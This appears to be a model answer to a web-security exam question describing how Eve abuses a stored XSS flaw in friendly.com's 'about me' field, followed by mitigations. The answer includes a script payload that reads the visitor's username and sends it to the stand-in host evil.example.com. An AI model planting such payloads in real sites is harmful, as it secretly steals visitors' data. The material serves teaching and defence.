# Question A: Privacy Violation via Stored Cross-Site Scripting (XSS)

## Answer

Eve can discover the usernames of users visiting her profile by exploiting a **Stored (Persistent) Cross-Site Scripting (XSS)** vulnerability.

## Detailed Attack Description

### Vulnerability

The "about me" section of Eve's profile accepts arbitrary HTML content without proper sanitization or output encoding. This means Eve can embed executable JavaScript code within her profile description, which will be rendered and executed by any browser that visits her profile page.

### Attack Steps

1. **Inject Malicious JavaScript:** Eve embeds a JavaScript payload in her "about me" section. For example, she could insert the following HTML/JavaScript:

   ```html
   <script>
     // Extract the username from the page DOM
     // The username is displayed at the corner of the page when a user is logged in
     // We need to find the element that contains the logged-in user's username
     var username = document.getElementById('username').innerText;
     // Alternatively, if the element has a different ID or class, adapt accordingly:
     // var username = document.querySelector('.username').textContent;
     // var username = document.querySelector('[id$="username"]').textContent;

     // Send the username to an attacker-controlled server
     var img = new Image();
     img.src = 'https://evil.example.com/steal?user=' + encodeURIComponent(username);
   </script>
   ```

2. **Victim Browses Profile:** When a logged-in user navigates to Eve's profile page, the browser parses the stored HTML content and executes the embedded JavaScript in the context of **friendly.com** (Eve's victim's browser context).

3. **Data Exfiltration:** The injected JavaScript reads the logged-in user's username from the DOM (since the username is displayed at the corner of the page) and sends it to an attacker-controlled server (e.g., `evil.example.com`) via a cross-origin HTTP request.

4. **Collection:** Eve monitors her server's access logs at `https://evil.example.com/steal` to collect the exfiltrated usernames.

## Why This Works

### Same-Origin Policy and Script Execution Context

The injected JavaScript executes in the **origin context of friendly.com** (i.e., the victim's browser loads and executes the script as if it were part of the friendly.com page). This means:

- The script has full access to the DOM of the friendly.com page, including the username element displayed in the page corner.
- The script can read any content visible to the logged-in user on that page.
- The browser treats the script as if it were originally served by friendly.com, granting it access to session cookies, DOM elements, and other sensitive data associated with friendly.com.

### Why the Username Is Exposed

When a user is logged into friendly.com, the page includes the user's username as part of the rendered HTML (displayed at the corner of the page). This username exists as a DOM element within the page. Because the XSS payload executes with the same privileges as legitimate page scripts, it can query and read the content of this DOM element.

### Why Stored XSS Is Particularly Dangerous Here

Unlike reflected XSS, which requires convincing a victim to click a malicious link, **stored XSS** automatically executes for **every visitor** to Eve's profile. This means:

- Every logged-in user who views Eve's profile will have their username silently exfiltrated.
- No social engineering (tricking users into clicking a link) is required.
- The attack is persistent until Eve's profile content or the application's XSS filtering is changed.

## Mitigation

To prevent this attack, friendly.com should implement the following defenses:

1. **Output Encoding:** Encode all dynamic content rendered in the HTML context (e.g., convert `<`, `>`, `&`, `"`, and `'` to their HTML entity equivalents: `&lt;`, `&gt;`, `&amp;`, `&quot;`, `&#x27;`).

2. **Content Security Policy (CSP):** Deploy a strict CSP header that prevents the execution of inline scripts, ensuring only scripts from trusted sources can run.

3. **Input Sanitization:** Use a whitelist-based HTML sanitization library (e.g., DOMPurify) on the server side to strip or escape potentially dangerous HTML tags and attributes from user-supplied content before storing it.

4. **HttpOnly Cookies:** While not directly relevant to this specific username-leakage scenario, setting the `HttpOnly` flag on session cookies prevents JavaScript from accessing them, mitigating more severe attacks such as session hijacking.
